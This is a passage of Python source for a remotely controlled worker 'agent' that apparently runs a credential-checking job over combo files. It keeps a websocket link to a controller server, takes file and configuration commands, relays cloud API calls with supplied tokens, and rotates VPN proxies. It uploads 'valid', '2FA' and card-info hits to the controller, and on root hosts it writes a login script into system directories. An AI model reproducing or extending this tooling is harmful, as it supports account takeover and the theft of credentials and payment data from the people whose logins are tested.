                            is_card_file = full_restore and (
                                rel == "full_info_upas_valid.txt"
                                or (
                                    rel.startswith("full_info_by_collector/")
                                    and rel.endswith(".txt")
                                    and "/" not in rel[len("full_info_by_collector/"):]
                                    and bool(_SAFE_ID_RE.match(rel[len("full_info_by_collector/"):-4]))
                                )
                            )
                            if not is_line_file and not is_card_file:
                                continue
                            dst = os.path.join(out_root, folder, rel)
                            os.makedirs(os.path.dirname(dst), exist_ok=True)
                            text_in = zf.read(info).decode("utf-8", "ignore")
                            if is_card_file:
                                new_cards = [c.strip() for c in text_in.split(card_sep) if c.strip()]
                                if not new_cards:
                                    continue
                                ex_cards: list[str] = []
                                if os.path.isfile(dst):
                                    with open(dst, "r", encoding="utf-8", errors="ignore") as f_ex:
                                        ex_cards = [c.strip() for c in f_ex.read().split(card_sep) if c.strip()]
                                seen_c = set(ex_cards)
                                add_c = [c for c in new_cards if c not in seen_c and not seen_c.add(c)]
                                if add_c:
                                    merged = ex_cards + add_c
                                    with open(dst, "w", encoding="utf-8") as f_out:
                                        f_out.write(f"\n\n{card_sep}\n\n".join(merged) + f"\n\n{card_sep}\n")
                                    restored_files += 1
                                continue
                            new_lines = [ln for ln in text_in.splitlines() if ln.strip()]
                            if not new_lines:
                                continue
                            existing: list[str] = []
                            need_nl = False
                            if os.path.isfile(dst):
                                with open(dst, "r", encoding="utf-8", errors="ignore") as f_ex:
                                    raw_ex = f_ex.read()
                                need_nl = bool(raw_ex and not raw_ex.endswith("\n"))
                                existing = [ln for ln in raw_ex.splitlines() if ln.strip()]
                            seen = set(existing)
                            add = [ln for ln in new_lines if ln not in seen and not seen.add(ln)]
                            if add:
                                with open(dst, "a", encoding="utf-8") as f_out:
                                    if need_nl:
                                        f_out.write("\n")
                                    f_out.write("\n".join(add) + "\n")
                                restored_files += 1
                    return True, f"restored {restored_files} progress files"
            if ctype == "SET_INDUK":
                new_url = str(payload.get("new_induk_url") or "").strip()
                new_gw = str(payload.get("new_ufasproxy_url") or "").strip()
                new_gw_tok = str(payload.get("new_ufasproxy_token") or "").strip()
                if payload.get("use_agent_token") and not new_gw_tok:
                    new_gw_tok = self.token
                if not new_url and not new_gw and not new_gw_tok:
                    return False, "missing new_induk_url or new_ufasproxy_url"
                if new_url and not self._is_valid_http_url(new_url):
                    return False, "invalid new_induk_url"
                if new_gw and not self._is_valid_http_url(new_gw):
                    return False, "invalid new_ufasproxy_url"
                if new_gw_tok and any(c in ("\n", "\r", "\x00") or ord(c) < 32 for c in new_gw_tok):
                    return False, "invalid new_ufasproxy_token"
                if new_url and not self.apply_new_induk(new_url, reconnect_now=False):
                    return False, "invalid new_induk_url"
                if (new_gw or new_gw_tok) and not self.apply_new_ufasproxy(new_gw, new_gw_tok):
                    return False, "invalid new_ufasproxy_url"
                parts = [p for p in (f"induk={self.induk_url}" if new_url else "", f"gw={self.ufasproxy_url}" if (new_gw or new_gw_tok) else "") if p]
                return True, f"updated {', '.join(parts)}"
            if ctype == "PUT_FILE":
                scope = str(payload.get("scope") or "input").strip().lower()
                if scope != "input":
                    return False, "PUT_FILE only supports input scope"
                target = self._resolve_scoped_path(scope, str(payload.get("path") or ""))
                if self._is_path_in_active_job(target, scope):
                    return False, "cannot overwrite file used by active running job"
                if not payload.get("overwrite", True) and os.path.exists(target):
                    return False, "file already exists"
                furl = str(payload.get("file_url") or "").strip()
                if furl:
                    raw_bytes = self._http_request_raw("GET", furl, timeout=60.0)
                elif payload.get("content") is not None:
                    raw_bytes = str(payload.get("content")).encode("utf-8")
                else:
                    return False, "missing file_url or content"
                if len(raw_bytes) > 50 * 1024 * 1024:
                    return False, "file exceeds 50MB limit"
                os.makedirs(os.path.dirname(target), exist_ok=True)
                fd, tmp = tempfile.mkstemp(dir=os.path.dirname(target), prefix=".put_")
                try:
                    with os.fdopen(fd, "wb") as f:
                        f.write(raw_bytes)
                    os.replace(tmp, target)
                finally:
                    if os.path.exists(tmp):
                        with contextlib.suppress(OSError):
                            os.unlink(tmp)
                return True, f"wrote {os.path.basename(target)} ({len(raw_bytes)} bytes)"
            if ctype == "DELETE_FILE":
                scope = str(payload.get("scope") or "input").strip().lower()
                target = self._resolve_scoped_path(scope, str(payload.get("path") or ""), allow_dir=(scope == "output"))
                if self._is_path_in_active_job(target, scope):
                    return False, "cannot delete file used by active running job"
                if not os.path.exists(target):
                    if payload.get("ignore_missing"):
                        return True, "already clean"
                    return False, "file not found"
                if os.path.isdir(target):
                    shutil.rmtree(target)
                else:
                    os.remove(target)
                return True, f"deleted {os.path.basename(target)}"
            if ctype == "RENAME_FILE":
                scope = str(payload.get("scope") or "input").strip().lower()
                if scope != "input":
                    return False, "RENAME_FILE only supports input scope"
                src = self._resolve_scoped_path(scope, str(payload.get("src") or ""))
                dst = self._resolve_scoped_path(scope, str(payload.get("dst") or ""))
                if self._is_path_in_active_job(src, scope) or self._is_path_in_active_job(dst, scope):
                    return False, "cannot rename file used by active running job"
                if not os.path.isfile(src):
                    return False, "source file not found"
                if os.path.exists(dst):
                    return False, "destination file already exists"
                os.replace(src, dst)
                return True, f"renamed to {os.path.basename(dst)}"
            return False, f"unknown command {ctype}"
        except Exception as exc:
            return False, str(exc)[:250]

    def _resolve_scoped_path(self, scope: str, rel_path: str, *, allow_dir: bool = False) -> str:
        """Resolve a safe path inside work_dir/input or work_dir/output without symlink/dot-segment traversal."""
        if scope not in ("input", "output"):
            raise ValueError("invalid scope")
        norm = str(rel_path or "").replace("\\", "/").strip("/")
        if scope == "input" and norm.startswith("input/"):
            norm = norm[len("input/") :]
        if not norm or "\x00" in norm:
            raise ValueError("invalid path")
        parts = norm.split("/")
        if any(not seg or seg in (".", "..") or not re.match(r"^[A-Za-z0-9._-]+$", seg) for seg in parts):
            raise ValueError("invalid path segment")
        if scope == "input":
            if len(parts) != 1 or parts[0].startswith(".") or len(parts[0]) > 120 or not parts[0].lower().endswith(".txt"):
                raise ValueError("input path must be a single safe .txt filename")
        else:
            if not _SAFE_ID_RE.match(parts[0]):
                raise ValueError("invalid output folder")
            if not allow_dir and len(parts) < 2:
                raise ValueError("output file path required")
            if len(parts) > 3 or any(seg.startswith(".") for seg in parts[:-1]):
                raise ValueError("invalid output path depth")
            if len(parts) == 3 and parts[1] != "full_info_by_collector":
                raise ValueError("invalid output subfolder")
        base_dir = os.path.join(self.work_dir, scope)
        if os.path.islink(base_dir):
            raise ValueError("symlink base disallowed")
        cur = base_dir
        for seg in parts:
            cur = os.path.join(cur, seg)
            if os.path.islink(cur):
                raise ValueError("symlink disallowed")
        base_real = os.path.realpath(base_dir)
        target_real = os.path.realpath(cur)
        if os.path.commonpath([base_real, target_real]) != base_real or target_real == base_real:
            raise ValueError("path escapes scope")
        return cur

    def _is_path_in_active_job(self, abs_target: str, scope: str) -> bool:
        with self._job_lock:
            job = dict(self.active_job) if self.active_job else None
        if not job:
            return False
        pid = int(job.get("pid") or 0)
        if not _is_checker_pid_alive(pid, str(job.get("cmd_marker") or "")):
            return False
        tgt_real = os.path.realpath(abs_target)
        if scope == "output":
            out_dir = str(job.get("output_dir") or "")
            if out_dir:
                out_real = os.path.realpath(out_dir)
                if os.path.commonpath([out_real, tgt_real]) == out_real:
                    return True
        if scope == "input":
            local_p = str((job.get("payload") or {}).get("local_combo_path") or "")
            if local_p and os.path.realpath(os.path.join(self.work_dir, local_p)) == tgt_real:
                return True
        return False

    def _upload_scoped_file_sync(self, msg: dict) -> None:
        upload_url = str(msg.get("upload_url") or "").strip()
        if not upload_url:
            return
        max_bytes = max(1024, min(20 * 1024 * 1024, int(msg.get("max_bytes") or (5 * 1024 * 1024))))
        try:
            target = self._resolve_scoped_path(str(msg.get("scope") or "input").strip().lower(), str(msg.get("path") or ""))
            if not os.path.isfile(target):
                self._http_request("POST", upload_url, {"ok": False, "error": "file not found"}, timeout=15.0)
                return
            size = os.path.getsize(target)
            if size > max_bytes:
                self._http_request(
                    "POST",
                    upload_url,
                    {"ok": False, "error": f"file too large ({size} > {max_bytes} bytes)"},
                    timeout=15.0,
                )
                return
            with open(target, "rb") as f:
                raw = f.read(max_bytes + 1)
            self._http_request_raw("POST", upload_url, data=raw, content_type="application/octet-stream", timeout=45.0)
        except Exception as exc:
            with contextlib.suppress(Exception):
                self._http_request("POST", upload_url, {"ok": False, "error": str(exc)[:200]}, timeout=10.0)

    def _run_do_rpc_sync(self, msg: dict) -> None:
        upload_url = str(msg.get("upload_url") or "").strip()
        if not upload_url.startswith("/api/v1/agent/do-rpc/"):
            return
        method = str(msg.get("method") or "GET").strip().upper()
        path = str(msg.get("path") or "").strip()
        token = str(msg.get("token") or "").strip()
        provider = str(msg.get("provider") or "digitalocean").strip().lower()
        api_base = _CLOUD_RPC_BASES.get(provider, "")
        payload = msg.get("payload")
        if (
            not api_base
            or method not in ("GET", "POST")
            or not _DO_RPC_PATH_RE.match(path)
            or ".." in path
            or not token
            or any(ch.isspace() or ord(ch) < 32 for ch in token)
        ):
            with contextlib.suppress(Exception):
                self._http_request(
                    "POST",
                    upload_url,
                    {"status": 400, "data": {"message": "Invalid DO RPC request"}},
                    timeout=10.0,
                )
            return

        data = json.dumps(payload).encode("utf-8") if payload is not None else None
        req = urllib.request.Request(
            f"{api_base}{path}",
            data=data,
            headers={"Authorization": f"Bearer {token}", "Content-Type": "application/json"},
            method=method,
        )
        try:
            with urllib.request.urlopen(req, timeout=25.0) as resp:
                raw = resp.read().decode("utf-8", "replace")
                st = int(getattr(resp, "status", 200))
                body_obj = json.loads(raw) if raw else {}
        except urllib.error.HTTPError as he:
            raw = he.read().decode("utf-8", "replace")
            with contextlib.suppress(Exception):
                he.close()
            st = int(he.code)
            try:
                body_obj = json.loads(raw)
            except Exception:
                body_obj = {"message": raw[:200]}
        except (urllib.error.URLError, TimeoutError, OSError, json.JSONDecodeError) as exc:
            st = 502
            body_obj = {"message": str(exc)[:200]}
        if not isinstance(body_obj, dict):
            body_obj = {"data": body_obj}
        with contextlib.suppress(Exception):
            self._http_request("POST", upload_url, {"status": st, "data": body_obj}, timeout=15.0)

    def _scan_local_inputs(self) -> list[dict]:
        found: list[dict] = []
        in_dir = os.path.join(self.work_dir, "input")
        if os.path.isdir(in_dir):
            for fn in sorted(os.listdir(in_dir)):
                fp = os.path.join(in_dir, fn)
                if fn.lower().endswith(".txt") and os.path.isfile(fp) and not os.path.islink(fp):
                    with contextlib.suppress(OSError):
                        st = os.stat(fp)
                        found.append({"path": f"input/{fn}", "size": st.st_size, "mtime": int(st.st_mtime)})
        return found[:200]

    def build_telemetry(self) -> dict:
        with self._job_lock:
            if self.proc is not None:
                self.proc.poll()
            job = dict(self.active_job) if self.active_job else None
        pid = int((job or {}).get("pid") or 0)
        alive = _is_checker_pid_alive(pid, str((job or {}).get("cmd_marker") or "")) if job else False
        snap = {}
        if job and os.path.isfile(job.get("status_json", "")):
            try:
                snap = json.loads(open(job["status_json"], "r", encoding="utf-8").read())
            except Exception:
                pass
        stats_s = snap.get("stats") or {}
        if job and alive:
            agent_state = "ROTATING" if (snap.get("vpn") or {}).get("rotating") else "RUNNING"
        elif job and not alive:
            st = str(stats_s.get("status") or "").upper()
            exit_reason = self._read_status_exit_reason(snap)
            if exit_reason == "quota_exceeded":
                agent_state = "IDLE"
                stats_s["status"] = "QUOTA_EXCEEDED"
                stats_s["exit_reason"] = "quota_exceeded"
                if not (snap.get("log_tail") or []):
                    snap["log_tail"] = ["[agent] Hybrid DataImpulse quota limit reached — paused (IDLE)"]
            else:
                agent_state = "ERROR" if st == "ABORTED" else "IDLE"
                if st in ("", "RUNNING"):
                    stats_s["status"] = "STOPPED"
                if not (snap.get("log_tail") or []):
                    crash_tail = self._read_checker_log_tail(str(job.get("job_id") or ""))
                    if crash_tail:
                        snap["log_tail"] = crash_tail
            stats_s["workers_live"] = 0
        else:
            agent_state = "IDLE"
        log_tail_out = (snap.get("log_tail") or self._dead_crash_logs or [])[-50:]
        return {
            "type": "telemetry",
            "agent_state": agent_state,
            "os_info": self.os_info,
            "agent_version": self.agent_version,
            "job_id": (job or {}).get("job_id", ""),
            "progress": stats_s,
            "smart": snap.get("smart") or {},
            "vpn": snap.get("vpn") or {},
            "top_hits": snap.get("top_hits") or [],
            "log_tail": log_tail_out,
            "local_inputs": self._scan_local_inputs(),
            "host": self.read_host_metrics(),
            "benchmark": self.benchmark,
        }

    def flush_hits_sync(self) -> None:
        with self._flush_lock:
            with self._job_lock:
                job = dict(self.active_job) if self.active_job else None
            if not job:
                return
            out_dir = job.get("output_dir") or ""
            offsets = dict(job.get("offsets") or {})
            batches, next_offsets = self.tail_new_hits(out_dir, offsets)
            saved_offsets = dict(offsets)
            file_map = {"VALID": "hit_valid.txt", "OTP": "hit_2fa.txt"}
            failed_any = False
            try:
                for htype, lines in batches.items():
                    if not lines:
                        continue
                    try:
                        for idx in range(0, len(lines), 2000):
                            chunk = lines[idx : idx + 2000]
                            self._http_request(
                                "POST",
                                "/api/v1/agent/hits",
                                {"job_id": job["job_id"], "hit_type": htype, "lines": chunk},
                            )
                        fn = file_map.get(htype)
                        if fn and fn in next_offsets:
                            saved_offsets[fn] = next_offsets[fn]
                    except Exception:
                        failed_any = True
                        raise
            finally:
                if not failed_any and next_offsets != offsets:
                    saved_offsets = next_offsets
                if saved_offsets != offsets:
                    with self._job_lock:
                        if self.active_job and self.active_job.get("job_id") == job.get("job_id"):
                            self.active_job["offsets"] = saved_offsets
                            self.save_active_job(self.active_job)

    def _ensure_login_notify_installed(self) -> None:
        """Install/refresh PAM & profile.d SSH/console login alert on Linux root hosts."""
        if os.name == "nt" or os.path.isdir("/data/data/com.termux") or self.os_info.startswith("termux-"):
            return
        try:
            if hasattr(os, "geteuid") and os.geteuid() != 0:
                return
            src = os.path.join(self.work_dir, "scripts", "login-notify.sh")
            if not os.path.isfile(src):
                return
            with open(src, "rb") as fh:
                raw = fh.read()
            dst = "/usr/local/bin/login-notify.sh"
            cur = b""
            if os.path.isfile(dst):
                with contextlib.suppress(OSError):
                    with open(dst, "rb") as dfh:
                        cur = dfh.read()
            if cur != raw:
                tmp = f"{dst}.tmp.{os.getpid()}"
                with open(tmp, "wb") as tfh:
                    tfh.write(raw)
                os.chmod(tmp, 0o755)
                os.replace(tmp, dst)
            else:
                os.chmod(dst, 0o755)

            # shortcut: profile.d login alert only; avoid auto-editing /etc/pam.d/* auth stacks
            if os.path.isdir("/etc/profile.d"):
                prof = "/etc/profile.d/login-notify.sh"
                if not os.path.isfile(prof):
                    with open(prof, "w", encoding="utf-8") as pfh:
                        pfh.write('[ -n "${PS1:-}" ] && /usr/local/bin/login-notify.sh || true\n')
                    os.chmod(prof, 0o755)
        except Exception:
            pass

    async def run_forever(self) -> None:
        import websockets

        self._ensure_agent_killmode_process()
        self._ensure_login_notify_installed()
        if self.benchmark is None:
            self.run_benchmark()
        self.load_or_reattach_job()

        with contextlib.suppress(Exception):
            def _on_sigterm(_signum, _frame):
                self._stop_requested = True
                self._reconnect_needed = True

            signal.signal(signal.SIGTERM, _on_sigterm)

        backoff = 2.0
        disconnected_since: float | None = None
        while not self._stop_requested:
            self._reconnect_needed = False
            ws_url = _ws_url_from_http(self.induk_url)
            try:
                async with websockets.connect(
                    ws_url, additional_headers={"Authorization": f"Bearer {self.token}"}, ping_interval=20
                ) as ws:
                    backoff = 2.0
                    disconnected_since = None

                    async def _sender() -> None:
                        while not self._reconnect_needed:
                            tel = await asyncio.to_thread(self.build_telemetry)
                            await ws.send(json.dumps(tel))
                            for _ in range(30):
                                if self._reconnect_needed:
                                    break
                                await asyncio.sleep(0.1)
                        await ws.close()

                    async def _syncer() -> None:
                        # Keep blocking HTTP hit/zip uploads decoupled so telemetry never starves past offline threshold.
                        await asyncio.to_thread(self._safe_upload_all_outputs)
                        while not self._reconnect_needed:
                            if self._archive_sync_needed:
                                self._archive_sync_needed = False
                                await asyncio.to_thread(self._safe_upload_all_outputs)
                            await asyncio.to_thread(self._safe_sync_manual_job)
                            await asyncio.to_thread(self._safe_flush_hits)
                            await asyncio.to_thread(self._safe_sync_partial_output)
                            resumed, res_reason = await asyncio.to_thread(self._try_auto_resume_dead_job)
                            if not resumed and res_reason not in ("busy", "transient_error", "alive"):
                                await asyncio.to_thread(self._safe_upload_finished_output)
                            for _ in range(30):
                                if self._reconnect_needed:
                                    break
                                await asyncio.sleep(0.1)

                    fetch_sem = asyncio.Semaphore(4)

                    async def _run_fetch_file(fmsg: dict) -> None:
                        async with fetch_sem:
                            await asyncio.to_thread(self._upload_scoped_file_sync, fmsg)

                    async def _run_do_rpc(dmsg: dict) -> None:
                        async with fetch_sem:
                            await asyncio.to_thread(self._run_do_rpc_sync, dmsg)

                    restore_tasks: set[asyncio.Task] = set()

                    async def _run_cmd(cmd: dict, wait_tasks: list[asyncio.Task] | None = None) -> None:
                        if wait_tasks:
                            await asyncio.gather(*wait_tasks, return_exceptions=True)
                        cmd_id = str(cmd.get("cmd_id") or "")
                        rec = None
                        dup_seen = False
                        wait_rec = None
                        with self._cmd_lock:
                            if cmd_id and cmd_id in self.seen_cmds:
                                dup_seen = True
                            elif cmd_id and cmd_id in self._inflight_cmds:
                                wait_rec = self._inflight_cmds[cmd_id]
                            elif cmd_id:
                                rec = {"ev": threading.Event(), "ok": False, "detail": "interrupted"}
                                self._inflight_cmds[cmd_id] = rec
                        if dup_seen:
                            ok, detail = True, "duplicate ignored"
                        elif wait_rec is not None:
                            await asyncio.to_thread(wait_rec["ev"].wait, 120.0)
                            ok, detail = bool(wait_rec["ok"]), str(wait_rec["detail"])
                        else:
                            def _exec_and_track() -> tuple[bool, str]:
                                try:
                                    res_ok, res_det = self.execute_command(cmd)
                                    if rec is not None:
                                        rec["ok"] = res_ok
                                        rec["detail"] = res_det
                                    if res_ok and cmd_id:
                                        self.mark_cmd_seen(cmd_id)
                                    return res_ok, res_det
                                finally:
                                    if rec is not None:
                                        rec["ev"].set()
                                        with self._cmd_lock:
                                            self._inflight_cmds.pop(cmd_id, None)

                            ok, detail = await asyncio.to_thread(_exec_and_track)
                        with contextlib.suppress(Exception):
                            await ws.send(json.dumps({"type": "cmd_ack", "cmd_id": cmd_id, "ok": ok, "message": detail}))
                        if self._pending_reconnect:
                            self._pending_reconnect = False
                            self._reconnect_needed = True
                        if self._reload_pending:
                            with contextlib.suppress(Exception):
                                await ws.close()

                    async def _receiver() -> None:
                        async for raw in ws:
                            msg = json.loads(raw)
                            mtype = msg.get("type")
                            if mtype == "fetch_file":
                                task = asyncio.create_task(_run_fetch_file(msg))
                                self._fetch_tasks.add(task)
                                task.add_done_callback(self._fetch_tasks.discard)
                                continue
                            if mtype == "do_rpc":
                                task = asyncio.create_task(_run_do_rpc(msg))
                                self._fetch_tasks.add(task)
                                task.add_done_callback(self._fetch_tasks.discard)
                                continue
                            if mtype == "command":
                                cmd = msg.get("command") or {}
                                ctype_u = str(cmd.get("type") or "").upper()
                                wait_for = list(restore_tasks) if ctype_u in ("START", "RESTART") and restore_tasks else None
                                task = asyncio.create_task(_run_cmd(cmd, wait_tasks=wait_for))
                                self._cmd_tasks.add(task)
                                task.add_done_callback(self._cmd_tasks.discard)
                                if ctype_u == "RESTORE_OUTPUTS":
                                    restore_tasks.add(task)
                                    task.add_done_callback(restore_tasks.discard)

                    t_send = asyncio.create_task(_sender())
                    t_sync = asyncio.create_task(_syncer())
                    t_recv = asyncio.create_task(_receiver())
                    done, pending = await asyncio.wait((t_send, t_sync, t_recv), return_when=asyncio.FIRST_COMPLETED)
                    for t in list(pending) + list(self._fetch_tasks) + list(self._cmd_tasks):
                        t.cancel()
                    await asyncio.gather(*pending, *list(self._fetch_tasks), *list(self._cmd_tasks), return_exceptions=True)
                    self._fetch_tasks.clear()
                    self._cmd_tasks.clear()
                    if self._reload_pending:
                        self._reload_pending = False
                        if os.name == "nt":
                            if os.environ.get("UFAS_AGENT_WRAPPER") == "1":
                                raise SystemExit(42)
                            det = getattr(subprocess, "DETACHED_PROCESS", 0)
                            cpg = getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0)
                            subprocess.Popen(
                                [sys.executable, os.path.abspath(sys.argv[0]), *sys.argv[1:]],
                                cwd=self.work_dir,
                                stdin=subprocess.DEVNULL,
                                close_fds=True,
                                creationflags=det | cpg,
                            )
                            raise SystemExit(0)
                        os.execv(sys.executable, [sys.executable, *sys.argv])
                    for t in done:
                        t.result()
            except Exception as exc:
                print(f"[agent] ws reconnect ({type(exc).__name__}): {str(exc)[:140]}", file=sys.stderr, flush=True)
                if disconnected_since is None:
                    disconnected_since = time.monotonic()
                if self.pointer_url and (time.monotonic() - disconnected_since) >= 60.0:
                    cfg = await asyncio.to_thread(self.resolve_pointer_config, self.pointer_url)
                    if cfg.get("ufasproxy_url") and cfg["ufasproxy_url"] != self.ufasproxy_url:
                        new_gw_tok = self.token if self._is_induk_vpn_url(cfg["ufasproxy_url"]) else ""
                        await asyncio.to_thread(self.apply_new_ufasproxy, cfg["ufasproxy_url"], new_gw_tok)
                    cand = cfg.get("induk_url")
                    if cand and cand != self.induk_url:
                        if await asyncio.to_thread(self.apply_new_induk, cand):
                            backoff = 1.0
                        disconnected_since = time.monotonic()
                await asyncio.sleep(backoff)
                backoff = min(30.0, backoff * 1.5)

    def _safe_flush_hits(self) -> None:
        try:
            self.flush_hits_sync()
        except Exception:
            pass

    @staticmethod
    def _write_folder_to_zip(zf: zipfile.ZipFile, folder_dir: str, prefix: str = "") -> int:
        added = 0
        for fname in ("hit_valid.txt", "hit_2fa.txt", "invalid.txt", "err.txt", "full_info_upas_valid.txt", ".done_valid.txt"):
            fp = os.path.join(folder_dir, fname)
            if os.path.isfile(fp) and not os.path.islink(fp) and os.path.getsize(fp) > 0:
                zf.write(fp, arcname=f"{prefix}{fname}")
                added += 1
        col_dir = os.path.join(folder_dir, "full_info_by_collector")
        if os.path.isdir(col_dir) and not os.path.islink(col_dir):
            for fn in sorted(os.listdir(col_dir)):
                fp = os.path.join(col_dir, fn)
                if re.match(r"^[A-Za-z0-9._-]{1,64}\.txt\Z", fn) and os.path.isfile(fp) and not os.path.islink(fp) and os.path.getsize(fp) > 0:
                    zf.write(fp, arcname=f"{prefix}full_info_by_collector/{fn}")
                    added += 1
        return added

    @staticmethod
    def _build_output_zip_bytes(out_dir: str) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            MuseAgent._write_folder_to_zip(zf, out_dir, prefix="")
        return buf.getvalue()

    def _archive_fingerprint(self, base_out: str) -> tuple[tuple[str, int, int], ...]:
        items: list[tuple[str, int, int]] = []
        track = ("hit_valid.txt", "hit_2fa.txt", "invalid.txt", "err.txt", "full_info_upas_valid.txt", ".done_valid.txt")
        for folder in sorted(os.listdir(base_out)):
            if not _SAFE_ID_RE.match(folder) or ".." in folder:
                continue
            fdir = os.path.join(base_out, folder)
            if not os.path.isdir(fdir) or os.path.islink(fdir):
                continue
            for fn in track:
                fp = os.path.join(fdir, fn)
                if os.path.isfile(fp) and not os.path.islink(fp):
                    with contextlib.suppress(OSError):
                        st = os.stat(fp)
                        if st.st_size > 0:
                            items.append((f"{folder}/{fn}", st.st_size, getattr(st, "st_mtime_ns", int(st.st_mtime * 1e9))))
            col_dir = os.path.join(fdir, "full_info_by_collector")
            if os.path.isdir(col_dir) and not os.path.islink(col_dir):
                for fn in sorted(os.listdir(col_dir)):
                    fp = os.path.join(col_dir, fn)
                    if re.match(r"^[A-Za-z0-9._-]{1,64}\.txt\Z", fn) and os.path.isfile(fp) and not os.path.islink(fp):
                        with contextlib.suppress(OSError):
                            st = os.stat(fp)
                            if st.st_size > 0:
                                items.append((f"{folder}/col/{fn}", st.st_size, getattr(st, "st_mtime_ns", int(st.st_mtime * 1e9))))
        return tuple(items)

    def collect_all_outputs_sync(self, force: bool = False) -> bool:
        with self._archive_lock:
            base_out = os.path.join(self.work_dir, "output")
            if not os.path.isdir(base_out) or os.path.islink(base_out):
                return False
            fp_sig = self._archive_fingerprint(base_out)
            if not fp_sig:
                return False
            if not force and fp_sig == self._last_archive_sig:
                return False
            buf = io.BytesIO()
            added = 0
            with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                for folder in sorted(os.listdir(base_out)):
                    if not _SAFE_ID_RE.match(folder) or ".." in folder:
                        continue
                    fdir = os.path.join(base_out, folder)
                    if not os.path.isdir(fdir) or os.path.islink(fdir):
                        continue
                    added += self._write_folder_to_zip(zf, fdir, prefix=f"{folder}/")
            if added == 0:
                return False
            self._http_request_raw(
                "POST",
                "/api/v1/agent/outputs-archive",
                data=buf.getvalue(),
                content_type="application/zip",
                timeout=60.0,
            )
            self._last_archive_sig = fp_sig
            return True

    def _safe_upload_all_outputs(self) -> None:
        try:
            self.collect_all_outputs_sync()
        except Exception:
            pass

    def _safe_sync_partial_output(self) -> None:
        if not self._lifecycle_lock.acquire(blocking=False):
            return
        try:
            with self._job_lock:
                job = dict(self.active_job) if self.active_job else None
        finally:
            self._lifecycle_lock.release()
        if not job or job.get("output_uploaded"):
            return
        now = time.monotonic()
        if self._last_partial_sync_t > 0.0 and (now - self._last_partial_sync_t) < 45.0:
            return
        try:
            out_dir = job.get("output_dir") or ""
            sig = tuple(
                os.path.getsize(os.path.join(out_dir, fn)) if os.path.isfile(os.path.join(out_dir, fn)) else 0
                for fn in ("full_info_upas_valid.txt", "hit_valid.txt", "hit_2fa.txt", "invalid.txt", "err.txt", ".done_valid.txt")
            )
            if not any(sig) or sig == tuple(job.get("_last_partial_sig") or ()):
                return
            with self._archive_lock:
                zbytes = self._build_output_zip_bytes(out_dir)
                with self._job_lock:
                    if not self.active_job or self.active_job.get("job_id") != job.get("job_id") or self.active_job.get("output_uploaded"):
                        return
                self._http_request_raw(
                    "POST",
                    f"/api/v1/agent/output/{job['job_id']}?partial=1",
                    data=zbytes,
                    content_type="application/zip",
                    timeout=30.0,
                )
                self._last_partial_sync_t = time.monotonic()
                with self._job_lock:
                    if self.active_job and self.active_job.get("job_id") == job.get("job_id"):
                        self.active_job["_last_partial_sig"] = list(sig)
        except Exception:
            pass

    def upload_finished_output_sync(self, force: bool = False) -> bool:
        if not force and not self._lifecycle_lock.acquire(blocking=False):
            return False
        try:
            with self._job_lock:
                proc_alive = False
                if self.proc is not None:
                    proc_alive = self.proc.poll() is None
                job = dict(self.active_job) if self.active_job else None
            if not job or job.get("output_uploaded"):
                return False
            pid = int(job.get("pid") or 0)
            if not force and (
                proc_alive
                or (self.proc is None and pid and _is_checker_pid_alive(pid, str(job.get("cmd_marker") or "")))
            ):
                return False
            out_dir = job.get("output_dir") or ""
            self._http_request_raw(
                "POST",
                f"/api/v1/agent/output/{job['job_id']}",
                data=self._build_output_zip_bytes(out_dir),
                content_type="application/zip",
                timeout=20.0 if force else 30.0,
            )
            with self._job_lock:
                if self.active_job and self.active_job.get("job_id") == job.get("job_id"):
                    self.active_job["output_uploaded"] = True
                    self.save_active_job(self.active_job)
            # Defer full multi-folder archive upload to background _syncer when force=True (STOP/START fast path).
            if force:
                self._archive_sync_needed = True
            else:
                self._safe_upload_all_outputs()
            return True
        finally:
            if not force:
                self._lifecycle_lock.release()

    def _safe_upload_finished_output(self, force: bool = False) -> bool:
        try:
            self.upload_finished_output_sync(force=force)
            return True
        except Exception:
            return False


def load_agent_env_defaults(work_dir: str, environ: dict[str, str] | None = None) -> dict[str, str]:
    """Populate missing agent env keys from .agent_state/agent.env, .env, /etc/ufasproxy-agent/env, or token.env."""
    env = os.environ if environ is None else environ
    keys = ("VPS_ID", "INDUK_URL", "AGENT_TOKEN", "INDUK_POINTER_URL", "UFASPROXY_URL", "UFASPROXY_TOKEN", "WORK_DIR", "ENV_FILE")
    cands = [os.path.join(work_dir, ".agent_state", "agent.env"), os.path.join(work_dir, ".env")]
    if os.name != "nt":
        cands.append("/etc/ufasproxy-agent/env")
    tok_env_fp = os.path.join(work_dir, "token.env")
    cands.append(tok_env_fp)
    for fp in cands:
        if not os.path.isfile(fp):
            continue
        is_tok_env = (fp == tok_env_fp)
        loaded_any = False
        with contextlib.suppress(OSError):
            for raw in open(fp, encoding="utf-8-sig", errors="ignore"):
                line = raw.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                if line.startswith("export "):
                    line = line[7:].strip()
                k, _, v = line.partition("=")
                k, v = k.strip(), v.strip()
                if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
                    v = v[1:-1]
                if k == "UFASPROXY_TOKEN" and is_tok_env and MuseAgent._is_induk_vpn_url(env.get("UFASPROXY_URL", "")):
                    continue
                if k in keys and v and not env.get(k):
                    env[k] = v
                    loaded_any = True
        if loaded_any and not env.get("ENV_FILE") and fp.endswith(("agent.env", "/env")):
            env["ENV_FILE"] = fp
    return env


def main() -> None:
    work_dir = os.environ.get("WORK_DIR") or os.path.dirname(os.path.abspath(__file__))
    load_agent_env_defaults(work_dir)
    missing = [k for k in ("INDUK_URL", "AGENT_TOKEN", "VPS_ID") if not os.environ.get(k)]
    if missing:
        if sys.stdin.isatty():
            import socket as _sock
            print("[*] Agent config missing — one-time setup (saved to .agent_state/agent.env)")
            if not os.environ.get("INDUK_URL"):
                os.environ["INDUK_URL"] = input("  INDUK_URL (e.g. https://your-induk-host): ").strip()
            if not os.environ.get("AGENT_TOKEN"):
                os.environ["AGENT_TOKEN"] = input("  AGENT_TOKEN (from Induk): ").strip()
            if not os.environ.get("VPS_ID"):
                def_id = re.sub(r"[^A-Za-z0-9._-]", "-", _sock.gethostname() or "worker").lower()[:32]
                os.environ["VPS_ID"] = (input(f"  VPS_ID [{def_id}]: ").strip() or def_id)
            if not os.environ.get("UFASPROXY_URL"):
